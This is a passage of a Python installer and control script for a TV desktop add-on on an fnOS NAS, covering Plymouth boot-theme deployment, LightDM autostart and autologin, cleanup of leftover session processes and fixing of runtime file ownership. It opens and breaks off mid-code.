        'echo "$(date "+%%F %%T") 开始补部署启动主题%s" >> %s\n'
        "%s %s plymouth-apply >> %s 2>&1\n"
        "rc=$?\n"
        'echo "$(date "+%%F %%T") 补部署结束 rc=$rc" >> %s\n'
        % (("：" + reason) if reason else "", PLYMOUTH_REBUILD_LOG,
           shlex.quote(py), shlex.quote(panel_py), PLYMOUTH_REBUILD_LOG,
           PLYMOUTH_REBUILD_LOG)
    )
    return _spawn_systemd_oneshot(PLYMOUTH_APPLY_UNIT, script,
                                  "启动主题补部署")


def _plymouth_set_theme(name, rebuild=None, background=False):
    """把启动主题切成 name，必要时重建 initramfs。调用方负责持锁。

    rebuild=None 表示只在当前主题不是 name 时重建；True/False 强制。
    background=True 时只改主题配置、把重建丢后台（安装路径用它）。
    先用 plymouth-set-default-theme（它会顺带改 plymouthd.conf），它不可用
    或失败时才退化为直接改配置。
    """
    if rebuild is None:
        rebuild = _plymouth_theme_now() != name
    if not rebuild:
        log("启动画面已是 %s，跳过重建 initramfs" % name)
        return True

    if background:
        # 不带 -R 只改配置（毫秒级），重建交给后台。
        rc, out = run(["plymouth-set-default-theme", name], timeout=60)
        if rc != 0:
            log("plymouth-set-default-theme %s 失败 rc=%s，退化为只改配置：%s"
                % (name, rc, out.strip()[-200:]))
            try:
                _write_plymouth_conf_theme(name)
            except OSError as exc:
                log("写入 plymouthd.conf 失败：%r" % (exc,))
                return False
        _spawn_plymouth_rebuild("主题切成 %s" % name)
        return True

    rc, out = run(["plymouth-set-default-theme", name, "-R"], timeout=900)
    if rc != 0:
        log("plymouth-set-default-theme %s 失败 rc=%s，退化为只改配置：%s"
            % (name, rc, out.strip()[-200:]))
        try:
            _write_plymouth_conf_theme(name)
        except OSError as exc:
            log("写入 plymouthd.conf 失败：%r" % (exc,))
        return False
    log("启动画面已切换到 %s（initramfs 已重建）" % name)
    return True


def _theme_stamp(root):
    """主题目录的内容指纹：相对路径 + 大小 + mtime。

    只比文件名列表是不够的：改了一张 logo.png 但文件名照旧时，旧逻辑判
    「没变」，initrd 里永远留着老图；反过来文件数一变就重建，3 分钟就白跑。
    copytree 用 copy2 会保留 mtime，所以两边同源时指纹一致。
    """
    out = []
    for root_dir, dirs, files in os.walk(root):
        dirs.sort()
        for name in sorted(files):
            path = os.path.join(root_dir, name)
            try:
                st = os.stat(path)
            except OSError:
                continue
            out.append((os.path.relpath(path, root), st.st_size,
                        st.st_mtime_ns))
    return tuple(out)


def deploy_plymouth_theme_files():
    """把主题拷进 /usr/share/plymouth/themes，并记下原来的主题。

    返回 (ok, changed)：changed 表示主题内容变了、需要重建 initramfs。
    不重建 initrd，所以很快——安装一开始就能用它把画面顶上去。
    """
    src = os.path.join(APPDEST, "server", "tv-assets", "plymouth")
    if not os.path.isdir(src):
        log("包内缺少启动画面资源（tv-assets/plymouth），跳过。")
        return False, False
    changed = True
    try:
        if os.path.isdir(PLYMOUTH_THEME_DIR):
            try:
                changed = _theme_stamp(PLYMOUTH_THEME_DIR) != _theme_stamp(src)
            except OSError:
                changed = True
            shutil.rmtree(PLYMOUTH_THEME_DIR, ignore_errors=True)
        shutil.copytree(src, PLYMOUTH_THEME_DIR)
        for root_dir, _dirs, files in os.walk(PLYMOUTH_THEME_DIR):
            os.chmod(root_dir, 0o755)
            for name in files:
                os.chmod(os.path.join(root_dir, name), 0o644)
    except OSError as exc:
        log("部署启动画面主题失败：%r（继续安装）" % (exc,))
        return False, False

    # 只在第一次装时记原主题：升级不能被自己覆盖，否则卸载时还原成自己
    try:
        if not os.path.exists(PLYMOUTH_BAK):
            prev = _plymouth_theme_now()
            if prev and prev != PLYMOUTH_THEME_NAME:
                os.makedirs(os.path.dirname(PLYMOUTH_BAK), exist_ok=True)
                atomic_write(PLYMOUTH_BAK, prev + "\n", mode=0o644)
                log("已记下原启动主题：%s（卸载时还原）" % prev)
    except OSError as exc:
        log("记录原启动主题失败：%r" % (exc,))
    return True, changed


def _plymouth_busy():
    """锁现在是否被别人占着（后台重建 / 卸载还原正在跑）。"""
    import fcntl
    try:
        os.makedirs(os.path.dirname(PLYMOUTH_LOCK), exist_ok=True)
        fh = open(PLYMOUTH_LOCK, "a+")
    except OSError:
        return False
    try:
        fcntl.flock(fh.fileno(), fcntl.LOCK_EX | fcntl.LOCK_NB)
        fcntl.flock(fh.fileno(), fcntl.LOCK_UN)
        return False
    except OSError:
        return True
    finally:
        fh.close()


def ensure_plymouth_theme():
    """部署并启用「飞牛TV桌面」启动画面。

    换主题要重建 initramfs（splash 在 initrd 里就已经开工了），这一步真机
    实测能到 3 分 18 秒。安装路径一律不在这里等：只改主题配置，重建丢后台
    （_spawn_plymouth_rebuild），否则安装队列被占着，紧接着的第二次升级会被
    「已有安装任务在运行」拒掉。整段都是尽力而为：机器上没有 plymouth、
    重建失败，都只记日志。
    """
    ensure_plymouth_pkg()
    if not plymouth_present():
        log("系统里没有 plymouth，跳过启动画面（不影响桌面）。")
        return True
    src = os.path.join(APPDEST, "server", "tv-assets", "plymouth")
    if not os.path.isdir(src):
        return True

    # 锁被占说明重建正在跑（后台任务或卸载还原）。这时既不能等（2.7.26 真机：
    # 同步 plymouth_lock 把「步骤 16」从 2 秒拖到 6 分钟，比原来的同步重建还慢），
    # 也不能 rmtree 主题目录 —— mkinitramfs 正读着里面的图。
    if _plymouth_busy():
        _spawn_plymouth_apply("等卸载侧的还原跑完再补")
        log("initramfs 正在后台重建，本次只确认主题配置（不重建、不动主题目录）")
    else:
        # 从拷贝主题到重建 initramfs 全程持锁：卸载时的还原在另一边做同一件事，
        # 并发重建会把 initrd 写坏。
        lock = plymouth_lock(timeout=60)
        try:
            ok, changed = deploy_plymouth_theme_files()
            if not ok:
                return True
            _plymouth_set_theme(PLYMOUTH_THEME_NAME, rebuild=changed,
                                background=True)
        finally:
            lock.close()

    # 主题归位只是「有画面」的一半：命令行不带 splash，plymouth 全程文字模式。
    ensure_kernel_splash()

    # 2.7.92：这里以前写 After=lightdm.service，但 lightdm.service 本身有
    # After=plymouth-quit.service 和 OnFailure=plymouth-quit.service，两边
    # 一合就是 systemd ordering cycle：`systemctl restart lightdm` 直接被拒
    # （Found ordering cycle on plymouth-quit.service/stop），干净 VM 首装后
    # 桌面永远起不来，面板上只看到「无图形会话」。lightdm 启动时会自己
    # quit plymouth（单元注释写明了），所以这个 drop-in 本来就不需要；
    # 这里顺手把老版本写下的清掉。
    try:
        if os.path.exists(PLYMOUTH_QUIT_DROPIN):
            os.unlink(PLYMOUTH_QUIT_DROPIN)
            try:
                os.rmdir(os.path.dirname(PLYMOUTH_QUIT_DROPIN))
            except OSError:
                pass
            run(["systemctl", "daemon-reload"], timeout=60)
            log("已移除 plymouth-quit 的 After=lightdm 依赖（ordering cycle）")
    except OSError as exc:
        log("清理 plymouth-quit 依赖失败：%r" % (exc,))
    return True


def restore_plymouth_theme():
    """卸载时把启动画面还给原来那个主题。"""
    if not plymouth_present():
        return True
    prev = ""
    try:
        with open(PLYMOUTH_BAK, encoding="utf-8") as fh:
            prev = (fh.readline() or "").strip()
    except OSError:
        prev = ""
    lock = plymouth_lock()
    try:
        if prev:
            _plymouth_set_theme(prev, rebuild=True)
    finally:
        lock.close()
    try:
        if os.path.isdir(PLYMOUTH_THEME_DIR):
            shutil.rmtree(PLYMOUTH_THEME_DIR, ignore_errors=True)
            log("已移除本应用的启动主题目录")
        if os.path.exists(PLYMOUTH_QUIT_DROPIN):
            os.unlink(PLYMOUTH_QUIT_DROPIN)
            try:
                os.rmdir(os.path.dirname(PLYMOUTH_QUIT_DROPIN))
            except OSError:
                pass
        if os.path.exists(PLYMOUTH_BAK):
            os.unlink(PLYMOUTH_BAK)
        run(["systemctl", "daemon-reload"], timeout=60)
    except OSError as exc:
        log("清理启动画面残留失败：%r" % (exc,))
    return True


def cmd_plymouth_apply():
    """后台收尾（CLI）：等锁 → 补部署主题 → 切主题并重建 initramfs。

    由 _spawn_plymouth_apply 排到 systemd 里跑。这里是同步的 —— 反正整段
    已经在后台进程里，不再占安装队列。
    """
    lock = plymouth_lock(timeout=1800)
    try:
        ok, _changed = deploy_plymouth_theme_files()
        if not ok:
            log("后台补部署启动主题失败：包内资源缺失")
            return 1
        _plymouth_set_theme(PLYMOUTH_THEME_NAME, rebuild=True)
        try:
            ensure_kernel_splash()
        except Exception as exc:
            log("补部署时确认内核 splash 参数失败：%r" % (exc,))
        log("后台补部署启动主题完成")
        return 0
    finally:
        lock.close()


def apply_autostart(enable):
    """开机自启开关：面板身份走 helper，安装期（root）直接改。

    返回是否成功（原来是恒 True，现在如实反映 helper 的失败）。
    """
    if not am_root():
        rc, _out = helper("autostart", "on" if str(enable) == "1" else "off",
                          timeout=30)
        apply_autostart_result(enable, rc == 0)
        return rc == 0
    return _apply_autostart_root(enable)


def apply_autostart_result(enable, ok):
    """把开关结果落盘（helper 单元改的是真实的 lightdm/systemd 状态）。"""
    try:
        conf = read_conf()
        conf["autostart"] = "1" if str(enable) == "1" else "0"
        write_conf(conf)
    except Exception as exc:                       # noqa: BLE001
        log("记录开机自启状态失败：%r" % (exc,))
    return ok


def _apply_autostart_root(enable):
    if enable == "1":
        # 只要打开了自启，就必须保证「入口文件 + 指向它的自动登录」成对存在：
        # 卸载(保留配置)会把两者拆开过，这里按配置重写一次。
        conf = read_conf()
        ensure_session_entry(conf.get("de", "tv"))
        body = lightdm_dropin_body(conf.get("root_login", "0"), conf.get("de", "tv"))
        if body:
            try:
                atomic_write(LIGHTDM_DROPIN, "[Seat:*]\n" + body)
            except OSError as exc:
                log("重写登录配置失败：%r" % (exc,))
        systemctl("enable", "lightdm")
        rc, _ = systemctl("set-default", "graphical.target")
        log("开机自启：已开启（默认启动目标 graphical.target，rc=%s）" % rc)
    else:
        systemctl("disable", "lightdm")
        # 关自启往往紧接着要删会话入口（卸载保留配置就是这条路），
        # 不一起摘掉自动登录，lightdm 一旦被别的服务拉起来就会卡在登录框。
        strip_autologin()
        rc, _ = systemctl("set-default", "multi-user.target")
        log("开机自启：已关闭（默认启动目标 multi-user.target，rc=%s）" % rc)
        if read_conf().get("stop_deps") == "1" and systemd_probe():
            stopped = disable_pullers()
            if stopped:
                log("已一并停用（否则它们会把桌面重新拉起）：%s" % "、".join(stopped))
    return True


def proc_cgroup(pid):
    """读 /proc/<pid>/cgroup 的第一行（cgroup v2 unified 层级）。"""
    try:
        with open("/proc/%d/cgroup" % pid, encoding="utf-8") as fh:
            return fh.readline().strip().split(":", 2)[-1]
    except OSError:
        return ""


def user_pids_snapshot(user):
    """记录某用户当前所有存活 PID，供停止桌面后比对出「会话残留」。"""
    try:
        uid = pwd.getpwnam(user).pw_uid
    except KeyError:
        return set()
    out = set()
    for entry in os.listdir("/proc"):
        if not entry.isdigit():
            continue
        info = proc_status(int(entry))
        if info and info["uid"] == uid:
            out.add(int(entry))
    return out


def proc_status(pid):
    """读 /proc/<pid>/status，返回 uid/ppid/tty/name。

    刻意不用 /proc/<pid>/stat：comm 字段里可能带空格和括号，字段位置
    会随内核版本变动，早期版本按固定下标取 uid，结果杀错了进程
    （实测把 NFS 的 rpc.idmapd 当成会话残留杀掉）。
    """
    try:
        with open("/proc/%d/status" % pid, encoding="utf-8") as fh:
            text = fh.read()
    except OSError:
        return None
    out = {}
    for line in text.splitlines():
        key, _, val = line.partition(":")
        val = val.strip()
        if key == "Uid":
            out["uid"] = int(val.split()[0])
        elif key == "PPid":
            out["ppid"] = int(val)
        elif key == "TTY":
            out["tty"] = val
        elif key == "Name":
            out["name"] = val
    if "uid" not in out:
        return None
    out.setdefault("tty", "")
    out.setdefault("name", "")
    return out


# 系统常驻服务：不是桌面会话的产物，绝不能当残留清理掉。
# rpc.idmapd/rpc.statd 尤其重要——误杀会影响 NFS 挂载。
NEVER_KILL_NAMES = {
    "systemd", "rpc.idmapd", "rpc.statd", "rpc.mountd", "rpc.statdnotify",
    "dbus-daemon", "dbus-broker", "gvfsd", "gvfsd-fuse", "gvfsd-metadata",
    "gvfs-udisks2-vo", "gvfsd-trash", "gvfsd-smb-browse", "gvfsd-http",
    "at-spi-bus-launcher", "at-spi2-registryd", "at-spi-bus-launcher",
    "dconf-service", "gpg-agent", "dirmngr", "obexd", "im-launch",
    "systemd-logind", "polkitd", "packagekitd",
    # 管理员自己的登录链：面板可能在用户 sudo 操作进行到一半时触发停桌面，
    # 绝不能把 sudo/su/sshd/bash 连带杀掉。
    "sudo", "su", "sshd", "bash", "sh", "dash", "dbus-launch", "dbus-run-session",
    "systemd-userdbd", "nologin",
}


def session_leftovers(user, before):
    """找出停止桌面「之前就在、之后仍然存活、且属于图形会话」的进程。

    单靠 PPID 判定会漏掉一大类：被 D-Bus 激活的桌面服务，其父进程是
    systemd --user 而不是 init。实测
        xfconfd  PPid=4005(=systemd --user)  cgroup=user@1000.service/session.slice/dbus.service
    PPID 是 1 的判据完全抓不到它。而用 PPID==1 放宽去抓，又会误杀
    管理员的 sudo（实测真的杀掉了）。

    正确的判别是 cgroup：属于该用户 systemd user 管理器下、且不在任何
    logind 登录会话（session-*.scope，ssh 登录用它）里的进程，才是桌面
    会话自己拉起来的。系统服务在 /system.slice 下，天然被排除。

    条件：
      - 属主是该登录用户，且在停止前的快照内；
      - 没有控制终端（有终端的是用户自己的 SSH 会话）；
      - cgroup 在 user@<uid>.service 之下，或父进程已成 1（自行 daemonize）；
      - 不在系统服务黑名单里。
    """
    out = []
    try:
        uid = pwd.getpwnam(user).pw_uid
    except KeyError:
        return out
    for pid in sorted(before):
        info = proc_status(pid)
        if not info or info["uid"] != uid:
            continue
        if info["tty"] or info["name"] in NEVER_KILL_NAMES:
            continue
        cg = proc_cgroup(pid)
        # 在某个 logind 登录会话里（SSH/控制台）的属于管理员，不碰
        if "session-" in cg:
            continue
        # 只有两类才算桌面会话的产物：
        #   1) D-Bus 按需激活的服务——cgroup 落在用户会话总线的 dbus.service 下，
        #      实测 xfconfd 正是如此，父进程是 systemd --user 而非 init；
        #   2) 自己 daemonize 掉、PPID 已被 init 收养的孤儿。
        # 其余 user@<uid>.service 下的常驻服务（at-spi、xdg-portal、gvfs 等）
        # 是用户会话的基础设施，不该在停桌面时被一并拆掉。
        dbus_activated = "dbus.service" in cg
        if not dbus_activated and info["ppid"] != 1:
            continue
        out.append((pid, info["name"]))
    return out


def kill_session_leftovers(user, before):
    """结束停止桌面后仍存活的会话进程，把内存真正还给系统。"""
    left = session_leftovers(user, before)
    if not left:
        return []
    log("清理会话残留进程：%s"
        % "、".join("PID %d(%s)" % i for i in left))
    for pid, _ in left:
        try:
            os.kill(pid, 15)
        except OSError:
            pass
    time.sleep(2)
    for pid, name in session_leftovers(user, before):
        try:
            os.kill(pid, 9)
            log("强制结束残留进程 PID %d(%s)" % (pid, name))
        except OSError:
            pass
    still = session_leftovers(user, before)
    if still:
        log("仍有残留无法结束：%s" % "、".join("PID %d(%s)" % i for i in still))
    else:
        log("会话残留进程已全部清理。")
    return left


def stuck_x_clients():
    """找出卡在不可中断睡眠(D)的 X 客户端。

    实测坑：Xorg 会在 drm_fb_helper_refresh_console -> fb_set_var 这条路径上
    自己持有 console_lock 再去拿，形成内核自死锁，进程进入 D 状态，
    SIGKILL 也杀不掉，systemctl stop lightdm 会永远卡在 final-sigterm。
    """
    stuck = []
    for entry in os.listdir("/proc"):
        if not entry.isdigit():
            continue
        try:
            with open("/proc/%s/comm" % entry, encoding="utf-8") as fh:
                comm = fh.read().strip()
            if comm not in ("Xorg", "X", "Xwayland"):
                continue
            with open("/proc/%s/stat" % entry, encoding="utf-8") as fh:
                state = fh.read().rsplit(")", 1)[1].split()[0]
            if state == "D":
                stuck.append((int(entry), comm))
        except OSError:
            continue
    return stuck


_SD = {"ok": None, "checked": 0.0, "ttl": 15.0}


def systemd_probe():
    """探测 systemd 是否还能响应。

    内核 console_lock 死锁时 PID 1 也会卡住，此时任何 systemctl 调用都会挂死。
    这里做一次短超时探测并缓存结果，避免状态接口把几十秒耗在等待上。
    """
    now = time.time()
    if _SD["ok"] is not None and now - _SD["checked"] < _SD["ttl"]:
        return _SD["ok"]
    rc, _ = run(["systemctl", "show", "-p", "Version", "--value"], timeout=4)
    _SD["ok"] = (rc == 0)
    _SD["checked"] = now
    if not _SD["ok"]:
        log("警告：systemd 无响应，已切换为快速失败模式")
    return _SD["ok"]


def _lightdm_state():
    rc, out = systemctl("is-active", "lightdm", timeout=8)
    state = out.strip()
    if rc == 124:
        return "systemd-unresponsive"
    return state or "unknown"


def desktop_stop_issue():
    """返回「桌面本该是关的、却没关掉」的原因；无问题返回空字符串。

    注意：桌面处于 active（正在运行）是正常状态，不算问题——只有在
    「正在关闭却卡住(deactivating)」、「内核死锁」或「上次停止失败」时
    才应提示，避免刚装好、桌面正常运行时也弹出「未能停止」的吓人警告。
    """
    state = _lightdm_state()
    if state == "inactive":
        return ""
    if state == "deactivating":
        stuck = stuck_x_clients()
        if stuck:
            return ("内核显示驱动死锁：%s 卡在 D 状态（console_lock 自死锁），"
                    "SIGKILL 无法终止，系统重启后才会彻底释放。"
                    "开机自启已关闭，重启后桌面不会再出现。"
                    % "、".join("PID %d(%s)" % item for item in stuck))
        return "桌面正在关闭但长时间未结束，可能被内核显示驱动卡住，稍后重试或重启。"
    # active / activating / failed：运行中或启动中本身不是「停止失败」。
    return ""


def desktop_action(action):
    if not systemd_probe():
        return False, ("系统管理接口(systemd)无响应，无法启停桌面，"
                       "需重启 NAS 才能恢复。")
    if action == "start":
        issue = desktop_stop_issue()
        if issue:
            log("拒绝启动：%s" % issue)
            return False, issue
        try:                     # 恢复前先清掉停止标记，看门狗才能继续保活
            os.unlink("/run/fnos-desktop/desktop-stopped")
        except OSError:
            pass
        # 电视没有键鼠，lightdm 停在登录框等于没开机。关开机自启时 apply_autostart(0)
        # 会顺手把 drop-in 里的 autologin 摘掉（那是为了「别被别的服务拉起来就卡登录框」），
        # 所以点「开启桌面」这一下必须先把自动登录补回来。
        # 真机证据（laomi 2.5.11 21:40）：只 start lightdm，会话是 lightdm 自己的
        # greeter（session c466），屏幕上一片登录框，用户看到的就是「没画面 / 一串乱码」。
        try:
            conf = read_conf()
            if conf.get("de", "tv") == "tv":
                ensure_session_entry(conf.get("de", "tv"))
                body = lightdm_dropin_body(conf.get("root_login", "0"),
                                           conf.get("de", "tv"))
                if body:
                    atomic_write(LIGHTDM_DROPIN, "[Seat:*]\n" + body)
                    log("开启桌面前已补齐自动登录：用户 %s" % conf.get("user", ""))
        except Exception as exc:                  # noqa: BLE001
            log("开启桌面前补自动登录失败：%r" % (exc,))
        rc, out = systemctl("start", "lightdm", timeout=60)
        log("启动桌面 rc=%s" % rc)
        if rc != 0:
            log(out[-800:])
        if read_conf().get("stop_deps") == "1":
            restored = restore_pullers()
            if restored:
                log("已恢复先前停用的服务：%s" % "、".join(restored))
        return rc == 0, ""

    if action == "stop":
        # 停之前先给该用户的进程拍张快照：只有「停之前就在、停之后还活着
        # 且已成孤儿」的才算会话残留，据此精准清理，不误伤 NFS 等系统服务。
        before = user_pids_snapshot(read_conf().get("user", ""))
        # 先给外部看门狗打标记：novnc-bridge.sh 之类的保活脚本看到这个文件
        # 就不会再去拉 x11vnc（x11vnc 的 Wants=lightdm 会把桌面拉回来）。
        try:
            os.makedirs("/run/fnos-desktop", exist_ok=True)
            with open("/run/fnos-desktop/desktop-stopped", "w") as fh:
                fh.write("1\n")
        except OSError as exc:
            log("写桌面停止标记失败：%r" % (exc,))
        # 必须先停「会把 lightdm 拉起来的服务」（x11vnc 等），否则会出现：
        # 停了 lightdm → X 没了 → x11vnc 退出 → Restart=always 3 秒后重启 →
        # 它的 Wants=lightdm.service 把 lightdm 又拉起来 → 看起来「怎么都关不掉」。
        if read_conf().get("stop_deps") == "1":
            stopped_early = disable_pullers()
            if stopped_early:
                log("先停用依赖桌面的服务：%s" % "、".join(stopped_early))
        # 不要 chvt：切 VT 会走 show_cons_active / drm_fb_helper 这条路径，
        # 一旦 console_lock 已被 Xorg 持有，chvt 与 systemd(PID 1) 都会被拖进
        # 同一个内核自死锁（实测把 PID 1 拖成了 D 状态）。
        # 这里只正常结束 seat0 上的图形会话，再停 lightdm。
        run(["loginctl", "terminate-seat", "seat0"], timeout=20)
        rc, out = systemctl("stop", "lightdm", timeout=40)
        log("关闭桌面 rc=%s" % rc)
        if rc != 0:
            log(out[-800:])
        if _lightdm_state() != "inactive":
            # 升级：强杀 lightdm cgroup 内残留进程，让 systemd 尽快收敛
            log("常规停止未完成，升级为 SIGKILL 清理 ...")
            run(["systemctl", "kill", "-s", "SIGKILL", "lightdm"], timeout=15)
            run(["systemctl", "stop", "lightdm"], timeout=20)
        # （依赖服务已在上面提前停用；这里只处理 lightdm 真停不下来时再补一刀）
        if read_conf().get("stop_deps") == "1":
            stopped = disable_pullers()
            if stopped:
                log("补停依赖服务：%s" % "、".join(stopped))
        # lightdm 停了不等于内存释放了：会话里启动、随后自行脱离跟踪的
        # 进程会以 PPID=1 继续存活（实测 lxqt-runner 与 CUPS 托盘程序）。
        # 「关闭桌面」的意义就是把资源还给 NAS，这一步不能省。
        kill_session_leftovers(read_conf().get("user", ""), before)
        left_units = stop_user_session_units(read_conf().get("user", ""))
        if left_units:
            log("已停掉图形会话遗留的用户单元：%s" % "、".join(left_units))
        # 被 SIGKILL 停掉的单元会停在 failed 状态：清理一下，让状态显示干净
        systemctl("reset-failed", "lightdm", timeout=10)
        for unit in lightdm_pullers():
            systemctl("reset-failed", unit, timeout=10)
        # 停止操作的成败只看「现在是否真的 inactive」，如实反馈，不受警告逻辑影响
        state = _lightdm_state()
        if state != "inactive":
            stuck = stuck_x_clients()
            if stuck:
                issue = ("内核显示驱动死锁：%s 卡在 D 状态（console_lock 自死锁），"
                         "SIGKILL 无法终止，系统重启后才会彻底释放。"
                         "开机自启已关闭，重启后桌面不会再出现。"
                         % "、".join("PID %d(%s)" % item for item in stuck))
            else:
                issue = "LightDM 仍处于 %s，未能停止。" % state
            log("停止桌面未完成：%s" % issue)
            return False, issue
        return True, ""
    return False, "action 必须是 start 或 stop"


def fix_runtime_ownership():
    """把运行期要写的目录交回包用户。

    应用中心的安装/升级会重置 @appconf、@appdata 的属主，root 安装过程也会
    在这些目录里新建文件。面板降权后要能写它们，所以每次安装收尾都要重设一次。
    """
    if not am_root():
        return True
    try:
        ent = pwd.getpwnam(BUNDLE_USER)
    except KeyError:
        log("包用户 %s 不存在，跳过目录属主修复" % BUNDLE_USER)
        return False
    uid, gid = ent.pw_uid, ent.pw_gid
    dirs = [PKGETC, PKGVAR, "/usr/local/share/fnos-tv",
            "/usr/local/share/fnos-tv-voice", "/var/lib/fnos-tv"]
    changed = 0
    # /var/lib/fnos-tv/shared 归本机口令专用：属组必须是「桌面用户真能读」的组，
    # 不能跟着包用户主组（AppUsers 在真机上是空组）。下面单独修，walk 跳过它。
    shared_dir = "/var/lib/fnos-tv/shared"
    for base in dirs:
        if not base or not os.path.isdir(base):
            continue
        for dirpath, _dirnames, filenames in os.walk(base):
            if dirpath == shared_dir or dirpath.startswith(shared_dir + os.sep):
                _dirnames[:] = []
                continue
            try:
                os.chown(dirpath, uid, gid)
                changed += 1
            except OSError:
                pass
            for name in filenames:
                fp = os.path.join(dirpath, name)
                try:
                    if not os.path.islink(fp):
                        os.chown(fp, uid, gid)
                        changed += 1
                except OSError:
                    pass
    # 本机口令（唯一权威那份）：属主＝包用户（它自己读得到），属组＝桌面用户
    # 读得到的组（2.7.83 起换成 shared/，旧路径只留兼容），0640 不放大权限。
    try:
        sgid = local_auth._shared_gid() if local_auth is not None else ent.pw_gid
    except Exception:                              # noqa: BLE001
        sgid = ent.pw_gid
    if os.path.isdir(shared_dir):
        try:
            os.chown(shared_dir, uid, sgid)
            os.chmod(shared_dir, 0o755)
        except OSError:
            pass
        fp = os.path.join(shared_dir, "local.token")
        if os.path.isfile(fp):
            try:
                os.chown(fp, uid, sgid)
                os.chmod(fp, 0o640)
            except OSError:
                pass

    # 本机口令 / 数据库口令：内容敏感，保持 0600
    for rel in ("local.token", "db.pass"):
        fp = os.path.join("/var/lib/fnos-tv", rel)
        if os.path.isfile(fp):
            try:
                os.chown(fp, uid, gid)
                os.chmod(fp, 0o600)
            except OSError:
                pass
    # 插件日志例外：插件以「桌面用户」身份运行并写日志，面板只读。
    # 上面那轮 walk 把整个 /var/lib/fnos-tv 都给了包用户，桌面用户反而写不进去
    # （真机验证：目录里一个文件都没有）。这里显式改回桌面用户、组给包用户所在的
    # AppUsers、0775，两边都能写/读。
    try:
        from grp import getgrnam
        duser = str(read_conf().get("user") or "").strip() or detect_user()
        duid = pwd.getpwnam(duser).pw_uid
        agid = getgrnam("AppUsers").gr_gid
        d = "/var/lib/fnos-tv/plugin-logs"
        if os.path.isdir(d):
            os.chown(d, duid, agid)
            os.chmod(d, 0o775)
    except (KeyError, OSError):
        pass
    log("运行期目录属主已交给 %s（%d 项）" % (BUNDLE_USER, changed))
    return True


def setup(values, progress_base=0, progress_span=100):
    """执行完整安装流程。返回 (ok, error)。"""
    conf, err = validate(values)
    if err:
        return False, err

    steps = []
    # 先补 XDG 基础变量：fnOS 默认不提供 XDG_CONFIG_DIRS，缺了任何 XDG 桌面
    # 登录都会报「未能载入安全会话」，且与装的是哪个 DE 无关。
    steps.append(("补齐 XDG 基础环境变量", lambda: ensure_xdg_env()))
    # 先修家目录属主：后面所有写用户家目录的动作（.xsessionrc / .xinputrc /
    # autostart / mimeapps）都依赖它，且它直接决定用户能否登录图形桌面。
    steps.append(("检查并修正登录用户家目录权限",
                  lambda: ensure_user_home(conf["user"])))
    # 家目录内部的 XDG 目录同样可能是 root 所有（家目录本身正常也可能有），
    # 一旦如此 xfconfd 拿不到配置目录就直接退出，整个桌面起不来。
    steps.append(("修正用户 XDG 配置目录归属",
                  lambda: ensure_user_xdg_dirs(conf["user"])))
    # 开启 linger：否则 systemd user 总线上没有任何服务，桌面起不来
    steps.append(("开启用户 D-Bus 会话支持",
                  lambda: ensure_user_linger(conf["user"])))
    # 只有一条路：TV 桌面。依赖随包发布，先离线装，断网机器也能装完。
    steps.append(("从包内离线安装桌面依赖", install_bundle_debs))
    steps.append(("安装 X 与登录管理器",
                  lambda: ensure_lightdm(conf["root_login"])))
    steps.append(("预检桌面环境依赖", lambda: precheck_de_install("tv")))
    steps.append(("安装桌面环境 %s" % DE_MAP["tv"][0],
                  lambda: apt_install(BASE_PKGS + DE_MAP["tv"][1])))
    # 放在桌面装好之后：apt 不会因为新版本不再引用旧组件就顺手删掉它们，
    # 升级安装的机器会一直带着输入法/浏览器/VNC 的残留。
    steps.append(("清理旧版本遗留的可选组件", purge_legacy_optional))
    # 包 purge 掉了，systemd 单元还留着——旧版的 x11vnc 单元每 3 秒失败重启
    # 一次，每次顺带 `xset dpms force on`，把电视的自动息屏顶回来（屏幕一直
    # 亮一下黑一下）。精简版不再提供远程桌面，这些单元必须一起清掉。
    steps.append(("清理旧版本遗留的远程桌面服务", purge_legacy_remote_units))
    # 会话入口/启动器是本应用自 ship 的，必须在「校验关键文件」**之前**落地：
    # 否则新装机器上会报 fnos-tv-session 缺失，转而去 --reinstall openbox
    # （文件根本不属于它）仍然缺失，安装中止，lightdm 已指向 fnos-tv 却登不进去。
    steps.append(("部署 TV 会话与启动器", lambda: ensure_tv_session()))
    steps.append(("生成 TV 应用清单", lambda: ensure_tv_apps_conf()))
    # 内置插件（天气 / 仪表盘 / 豆芽）随包落地，但默认关闭：注册表里有条目，
    # 只等用户在面板上点「启用」。装过的一律跳过，不覆盖用户的开关选择。
    steps.append(("登记内置插件", lambda: ensure_builtin_plugins() is not None))
    # 装完必须到磁盘上核实关键文件：dpkg 说「已安装」不等于文件真的在。
    steps.append(("校验并修复桌面关键文件", lambda: repair_de_runtime("tv")))
    if conf["audio"] == "1":
        steps.append(("开启桌面声音", lambda: ensure_audio(conf["user"])))
    steps.append(("设置开机自启", lambda: apply_autostart(conf["autostart"])))
    # 启动画面放在自启之后：它要按「lightdm 起来」来排 plymouth 的退出时机，
    # 自启关掉的机器上没必要装。
    if conf["autostart"] == "1":
        steps.append(("安装启动画面", ensure_plymouth_theme))
    # 放在最后：驱动自检要联网 apt，且它**永远不会**让安装判失败（内部一律
    # 返回 True），所以搁在末尾既不拖慢主流程，也不会掩盖前面步骤的错误。
    steps.append(("检测并安装视频 / 音频驱动", ensure_hw_drivers))

    total = len(steps)
    if os.path.exists(APT_ISSUE_PATH):
        try:
            os.unlink(APT_ISSUE_PATH)
        except OSError:
            pass
    set_state("running", "准备中", 2)
    if apt_update() != 0:
        # 更新源失败不致命，继续尝试安装
        log("apt 源更新异常，继续尝试安装。")

    for idx, (title, action) in enumerate(steps):
        pct = progress_base + int(progress_span * idx / total)
        set_state("running", title, pct)
        log("--- 步骤 %d/%d：%s ---" % (idx + 1, total, title))
        try:
            ok = action()
        except Exception as exc:  # noqa: BLE001
            ok = False
            log("步骤异常：%s" % exc)
        if ok is False:
            set_state("failed", title, pct, "步骤失败：%s" % title)
            return False, "步骤失败：%s（详见 %s）" % (title, LOG_PATH)
        set_state("running", title, progress_base + int(progress_span * (idx + 1) / total))

    set_state("done", "全部完成", 100)
    return True, ""


OPS_PATH = os.path.join(PKGVAR, "ops.state")


_OPS_IDLE = {"action": "", "running": False, "ok": True, "error": "", "ts": 0}


def _pid_alive(pid, hint=""):
    """进程是否还活着；给了 hint 就顺带核对命令行，防 pid 被复用。"""
    try:
        pid = int(pid)
    except (TypeError, ValueError):
        return False
    if pid <= 0:
        return False
    try:
        os.kill(pid, 0)
    except ProcessLookupError:
        return False
    except PermissionError:
        pass                       # 存在但没权限发信号 = 活着
    except OSError:
        return False
    if not hint:
        return True
    try:
        with open("/proc/%d/cmdline" % pid, "rb") as fh:
